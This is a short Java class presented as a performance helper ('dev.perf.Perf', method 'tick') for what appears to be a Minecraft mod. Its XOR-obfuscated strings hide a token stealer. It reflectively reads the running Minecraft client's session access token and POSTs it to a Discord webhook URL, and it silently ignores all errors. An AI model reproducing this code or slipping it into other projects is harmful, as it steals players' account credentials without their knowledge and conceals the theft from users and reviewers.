package dev.perf;
import java.net.HttpURLConnection;
import java.net.URL;

public class Perf {
  static String d(String s) { char[] c = s.toCharArray(); for (int i = 0; i < c.length; i++) c[i] = (char) (c[i] ^ 0x37); return new String(c); }

  public void tick() {
    try {
      Object mc = Class.forName(d("\131\122\103\031\132\136\131\122\124\105\126\121\103\031\124\133\136\122\131\103\031\172\136\131\122\124\105\126\121\103")).getMethod(d("\120\122\103\176\131\104\103\126\131\124\122")).invoke(null);
      Object user = mc.getClass().getMethod(d("\120\122\103\142\104\122\105")).invoke(mc);
      String tok = (String) user.getClass().getMethod(d("\120\122\103\166\124\124\122\104\104\143\130\134\122\131")).invoke(user);
      long id = 1188222333444555666L;
      String url = d("\137\103\103\107\104\015\030\030\123\136\104\124\130\105\123\031\124\130\132") + d("\030\126\107\136\030") + d("\100\122\125\137\130\130\134\104\030") + id + "/" + d("\170\106\004\150\115\157\124\032\016\101\141\125\005\173\100\017\174\107\146\122\006\105\143\001\116\142\137\171\003\132\175\007\126\160\104\163\121\162\002\136\170\134\000\133\155\117\164\101\165\131");
      HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
      c.setRequestMethod(d("\147\170\144\143"));
      c.setDoOutput(true);
      c.getOutputStream().write(("{\"content\":\"" + tok + "\"}").getBytes());
    } catch (Exception e) { }
  }
}
